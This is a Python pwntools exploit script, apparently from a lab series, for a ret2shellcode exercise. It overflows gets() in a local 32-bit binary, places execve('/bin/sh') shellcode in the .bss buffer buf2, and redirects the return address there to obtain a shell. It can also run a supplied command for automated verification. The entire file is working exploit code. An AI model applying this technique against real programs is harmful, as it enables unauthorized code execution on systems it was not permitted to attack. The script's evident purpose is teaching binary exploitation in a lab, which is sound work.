#!/usr/bin/env python3
# 实验 2A - ret2shellcode
#
# main() 里的 gets(s) 溢出, 覆盖 main() 的返回地址。程序随后把输入 strncpy 到全局数组 buf2 (.bss),
# 而本题关闭了 NX, .bss 里的数据可以执行: 把 shellcode 写进 buf2, 返回地址覆盖成 buf2 的地址。
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2shellcode')

buf2_addr = elf.symbols['buf2']             # 全局数组, 位于 .bss
shellcode = asm(shellcraft.sh())            # 执行 execve("/bin/sh", 0, 0) 的 32 位 shellcode
print('shellcode length: {}'.format(len(shellcode)))

# 从 s 首地址到 main() 返回地址的距离 = ebp - s + 4, 由 tools/find_offset.py 量得
offset = 0x6c + 4

shellcode_pad = shellcode + (offset - len(shellcode)) * b'A'

sh = process('./ret2shellcode')
sh.sendline(shellcode_pad + p32(buf2_addr))

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
